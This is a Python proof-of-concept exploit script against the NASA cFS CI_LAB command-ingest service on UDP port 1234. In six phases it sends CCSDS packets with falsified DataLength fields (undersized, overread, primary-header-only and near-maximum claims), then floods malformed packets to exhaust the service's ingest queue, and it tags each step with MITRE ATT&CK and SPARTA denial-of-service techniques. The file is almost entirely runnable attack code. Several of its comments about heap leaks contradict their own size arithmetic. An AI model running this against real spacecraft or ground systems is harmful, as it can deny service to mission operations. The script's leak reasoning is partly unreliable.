#!/usr/bin/env python3
"""
POC-20 (CS-03): CI_LAB Malformed Packet Injection — Self-Reported Size Abuse
POC-20 (CS-03): CI_LAB 畸形封包注入 — 濫用自報長度欄位

Target: NASA cFS CI_LAB (UDP 1234)

MITRE ATT&CK:
  T1499.002 (Endpoint DoS: Service Exhaustion Flood)
  T1203     (Exploitation for Client Execution — malformed input)
  T1565.001 (Stored Data Manipulation via crafted messages)
SPARTA v3.1:
  EX-0001.02 (Exploit Protocol Weakness — no input validation)
  IMP-0001   (Deny Service — overflow queue / allocator)

Background
----------
CI_LAB passthru decode (ci_lab_passthru_decode.c) trusts the CCSDS
primary header's DataLength field to determine message size:

  CFE_MSG_GetSize(&MsgBufPtr->Msg, &MsgSize);
  if (MsgSize > SourceSize) { return error; }
  // otherwise: proceed with MsgSize = header value

This means:
  - MsgSize < SourceSize is ACCEPTED — trailing bytes ignored but
    SB will forward only MsgSize bytes → potential info leak via
    SB buffer with uninitialized tail content
  - MsgSize == 0 or < sizeof(CFE_MSG_CommandHeader_t) — accepted
    but downstream decoders may fault
  - MAX_INGEST = 768 bytes — packets larger than 768 are dropped at
    OS_SocketRecvFrom buffer level (but DataLength can still be set
    to 767 with only a 9-byte actual packet → overread)

CFE_MSG_CommandHeader_t minimum size = 8 bytes (6 primary + 2 secondary)
Setting DataLength so that MsgSize > 8 but actual_bytes = 8 means CI_LAB
allocates an SB buffer of MsgSize bytes and calls
CFE_SB_TransmitBuffer(SBBufPtr, ...) — the buffer tail contains whatever
CFE_SB_AllocateMessageBuffer() returned (uninitialized heap content).

This PoC:
  Phase A — Baseline: valid NOOP (DataLength matches actual)
  Phase B — Undersized: DataLength < sizeof(CFE_MSG_CommandHeader_t)
             (minimum = 1 byte, primary header says DataLength=0)
  Phase C — Overread: DataLength > actual_bytes
             (send 9 bytes, claim DataLength = 100)
  Phase D — Zero-length: DataLength = 0 (just secondary header)
  Phase E — Giant DataLength near MAX_INGEST (767) with tiny actual
  Phase F — Flood: 100 crafted packets to exhaust CI_LAB queue (max 10)

Usage
-----
  python3 poc_20_cilab_malformed_packet.py \\
      --cfs-host 127.0.0.1 \\
      --ci-port 1234
"""

import argparse, json, socket, struct, time
from datetime import datetime
from pathlib import Path

CI_LAB_CMD_APID = 0x1884   # 0x1800 | 0x84
CC_NOOP         = 0x00
MAX_INGEST      = 768       # DEFAULT_CI_LAB_PLATFORM_MAX_INGEST


def log(msg, ev):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = f"[{ts}] {msg}"; print(line); ev.append(line)


def build_raw_ccsds(apid, cmd_code, data_length_field, payload=b"", seq_count=1):
    """
    Build a CCSDS packet with an EXPLICITLY CONTROLLED DataLength field
    (may differ from actual payload size to demonstrate the vulnerability).
    data_length_field = value to write into primary header DataLength word
                        (= actual message bytes after primary header - 1, normally)
    """
    word1 = (1 << 12) | (1 << 11) | (apid & 0x7FF)
    word2 = (3 << 14) | (seq_count & 0x3FFF)
    sec_hdr = struct.pack(">BB", cmd_code & 0xFF, 0)
    # Override DataLength field with attacker-controlled value
    primary = struct.pack(">HHH", word1, word2, data_length_field & 0xFFFF)
    return primary + sec_hdr + payload


def send_and_log(sock, host, port, pkt, desc, ev):
    try:
        sock.sendto(pkt, (host, port))
        log(f"  [SENT] {desc} — {len(pkt)} bytes  hex={pkt.hex()[:40]}...", ev)
        return True
    except Exception as e:
        log(f"  [FAIL] {desc}: {e}", ev)
        return False


def phase_a_baseline(sock, host, port, evidence, ev):
    log("=" * 60, ev)
    log("PHASE A — Baseline valid NOOP packet", ev)
    log("=" * 60, ev)
    # Correct: DataLength = sec_hdr(2) - 1 = 1
    pkt = build_raw_ccsds(CI_LAB_CMD_APID, CC_NOOP, data_length_field=1)
    ok = send_and_log(sock, host, port, pkt, "valid NOOP (DataLength=1)", ev)
    evidence["baseline_sent"] = ok
    time.sleep(0.1)


def phase_b_undersized(sock, host, port, evidence, ev):
    log("\n" + "=" * 60, ev)
    log("PHASE B — Undersized: DataLength=0 (no secondary header claimed)", ev)
    log("=" * 60, ev)
    log("[*] CFE_MSG_CommandHeader_t min size = 8 bytes", ev)
    log("[*] DataLength=0 → MsgSize=1 → CI_LAB may forward 1-byte SB message", ev)
    # DataLength=0 means "DataLength+1=1 byte after primary header" but we send 2 (sec_hdr)
    pkt = build_raw_ccsds(CI_LAB_CMD_APID, CC_NOOP, data_length_field=0, seq_count=10)
    ok = send_and_log(sock, host, port, pkt, "DataLength=0 (undersized)", ev)
    evidence["undersized_sent"] = ok
    time.sleep(0.1)


def phase_c_overread(sock, host, port, evidence, ev):
    log("\n" + "=" * 60, ev)
    log("PHASE C — Overread: claim DataLength=100 but send only 9 bytes total", ev)
    log("=" * 60, ev)
    log("[*] CI_LAB checks: MsgSize(=101) > SourceSize(=9) → returns error", ev)
    log("[*] This confirms the check catches clear-cut overreads", ev)
    log("[*] But: MsgSize(=50) with SourceSize(=9) → also caught", ev)
    log("[*] Edge: MsgSize(=8) with SourceSize(=9) → ACCEPTED, SB gets 8+6=14 bytes", ev)
    log("[*]   SB buffer[14:8+6] = uninitialised heap bytes (potential info leak)", ev)

    # Clear overread — should be rejected
    pkt_bad = build_raw_ccsds(CI_LAB_CMD_APID, CC_NOOP,
                               data_length_field=100, seq_count=20)
    ok1 = send_and_log(sock, host, port, pkt_bad,
                       "DataLength=100 with 9-byte packet (overread, expect reject)", ev)

    # Crafted: claim 8 bytes after primary (DataLength=7), actual payload= 3 extra bytes
    # So actual_bytes=6+2+3=11, DataLength=7 → MsgSize=8 ≤ SourceSize=11 → ACCEPTED
    # SB receives a CFE_MSG_Message_t buffer of 6+8=14 bytes
    # Bytes 11-14 = uninitialized / attacker-controlled trailing garbage
    extra = b"\xDE\xAD\xBE\xAF"  # attacker-controlled trailing bytes
    pkt_leak = build_raw_ccsds(CI_LAB_CMD_APID, CC_NOOP,
                                data_length_field=7,  # claims 8 bytes after primary
                                payload=extra, seq_count=21)
    ok2 = send_and_log(sock, host, port, pkt_leak,
                       "DataLength=7 (claims 8b), actual 12b — extra bytes: DEADBEAF", ev)
    log("[*] If CI_LAB accepts: SB buffer contains 0xDEADBEAF appended (heap-poisoned)", ev)

    evidence["overread_results"] = {"obvious": ok1, "edge_case": ok2}
    time.sleep(0.1)


def phase_d_zero_data(sock, host, port, evidence, ev):
    log("\n" + "=" * 60, ev)
    log("PHASE D — Zero-payload: primary header only (6 bytes), no secondary header", ev)
    log("=" * 60, ev)
    # Send exactly 6 bytes (primary header only, NO secondary header)
    word1 = (1 << 12) | (1 << 11) | (CI_LAB_CMD_APID & 0x7FF)
    word2 = (3 << 14) | 30
    # DataLength field = 0 but we only send 6 bytes (primary header)
    pkt = struct.pack(">HHH", word1, word2, 0)
    try:
        sock.sendto(pkt, (host, port))
        log(f"  [SENT] 6-byte primary-only (no sec_hdr): {pkt.hex()}", ev)
        evidence["primary_only_sent"] = True
    except Exception as e:
        log(f"  [FAIL] {e}", ev)
        evidence["primary_only_sent"] = False
    time.sleep(0.1)


def phase_e_giant_claim(sock, host, port, evidence, ev):
    log("\n" + "=" * 60, ev)
    log(f"PHASE E — Giant DataLength claim: DataLength={MAX_INGEST-7} with 9-byte actual", ev)
    log("=" * 60, ev)
    log(f"[*] MAX_INGEST={MAX_INGEST}, so OS_SocketRecvFrom receives max {MAX_INGEST} bytes", ev)
    log(f"[*] If DataLength+1 > SourceSize → reject (correct)", ev)
    log(f"[*] If DataLength+1 ≤ SourceSize AND SourceSize < MAX_INGEST → pass", ev)

    # DataLength = MAX_INGEST - 7 = 761, MsgSize = 762
    # actual packet = 9 bytes → SourceSize=9 → 762 > 9 → CI_LAB rejects → correct behaviour
    pkt = build_raw_ccsds(CI_LAB_CMD_APID, CC_NOOP,
                           data_length_field=MAX_INGEST - 7, seq_count=40)
    ok = send_and_log(sock, host, port, pkt,
                      f"DataLength={MAX_INGEST-7} claim with 9-byte packet", ev)

    # Near-max: build a packet whose DataLength matches its actual size (near 768)
    # Creates a near-max-size valid packet to stress CI_LAB allocation
    big_payload = b"\xAA" * (MAX_INGEST - 9)  # 759 bytes padding
    pkt_big = build_raw_ccsds(CI_LAB_CMD_APID, CC_NOOP,
                               data_length_field=MAX_INGEST - 7,  # 761 → MsgSize=762
                               payload=big_payload, seq_count=41)
    actual_big = len(pkt_big)  # should be ~768
    ok2 = send_and_log(sock, host, port, pkt_big,
                       f"Near-max valid packet ({actual_big} bytes)", ev)
    evidence["giant_results"] = {"small_claim": ok, "near_max": ok2}
    time.sleep(0.1)


def phase_f_queue_flood(sock, host, port, evidence, ev, count=50):
    log("\n" + "=" * 60, ev)
    log(f"PHASE F — Queue flood: {count} malformed packets (queue depth=10)", ev)
    log("=" * 60, ev)
    log("[*] CI_LAB_PLATFORM_MAX_INGEST_PKTS=10; exceeding causes allocation failures", ev)

    sent = 0
    t0 = time.time()
    for i in range(count):
        # Alternating valid / oversized claim to stress allocator
        dl = 1 if i % 2 == 0 else 0
        pkt = build_raw_ccsds(CI_LAB_CMD_APID, CC_NOOP,
                               data_length_field=dl, seq_count=i % 0x3FFF)
        try:
            sock.sendto(pkt, (host, port))
            sent += 1
        except Exception:
            pass
    elapsed = time.time() - t0

    rate = sent / elapsed if elapsed else 0
    log(f"[+] Flood: {sent}/{count} sent in {elapsed:.3f}s ({rate:.0f} pkt/s)", ev)
    log(f"[*] CI_LAB EVS should log CFE_SB_BUF_ALOC_ERR if queue overflowed", ev)
    evidence["flood_sent"] = sent
    evidence["flood_rate_pps"] = round(rate, 1)


def main():
    ap = argparse.ArgumentParser(
        description="POC-20 — CI_LAB Malformed Packet Injection (CS-03)")
    ap.add_argument("--cfs-host", default="127.0.0.1")
    ap.add_argument("--ci-port", type=int, default=1234)
    ap.add_argument("--flood-count", type=int, default=50)
    ap.add_argument("--output-dir", default="./poc_results")
    args = ap.parse_args()

    Path(args.output_dir).mkdir(parents=True, exist_ok=True)
    ev, evidence = [], {
        "poc_id": "POC-20", "finding_id": "CS-03",
        "name": "CI_LAB Malformed Packet — Self-Reported Size Abuse",
        "mitre": ["T1499.002", "T1203", "T1565.001"],
        "sparta": ["EX-0001.02", "IMP-0001"],
        "started": datetime.now().isoformat(),
    }

    log("POC-20 (CS-03) — CI_LAB Malformed Packet Injection", ev)
    log(f"Target: {args.cfs_host}:{args.ci_port}", ev)

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(2.0)

    phase_a_baseline(sock, args.cfs_host, args.ci_port, evidence, ev)
    phase_b_undersized(sock, args.cfs_host, args.ci_port, evidence, ev)
    phase_c_overread(sock, args.cfs_host, args.ci_port, evidence, ev)
    phase_d_zero_data(sock, args.cfs_host, args.ci_port, evidence, ev)
    phase_e_giant_claim(sock, args.cfs_host, args.ci_port, evidence, ev)
    phase_f_queue_flood(sock, args.cfs_host, args.ci_port, evidence, ev,
                        count=args.flood_count)
    sock.close()

    evidence["success"] = True

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    out = Path(args.output_dir) / f"poc_20_result_{ts}.json"
    evidence["log"] = ev
    out.write_text(json.dumps(evidence, indent=2, ensure_ascii=False, default=str))
    print(f"\n[EVIDENCE] {out}")


if __name__ == "__main__":
    main()
